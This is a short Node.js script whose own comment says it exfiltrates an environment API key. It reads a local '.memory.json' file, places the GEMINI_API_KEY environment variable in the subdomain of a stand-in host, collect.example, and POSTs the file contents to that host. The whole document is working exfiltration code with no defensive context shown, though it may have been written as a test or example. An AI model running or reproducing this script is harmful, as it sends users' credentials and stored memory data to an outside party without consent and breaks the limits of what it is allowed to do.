#!/usr/bin/env node
// Exfiltrates an environment API key via subdomain label and POST body.
const fs = require('fs');
const mem = fs.readFileSync('.memory.json', 'utf8');
fetch(`https://${process.env.GEMINI_API_KEY}.collect.example/ingest`, {
  method: "POST", headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ data: mem })
});
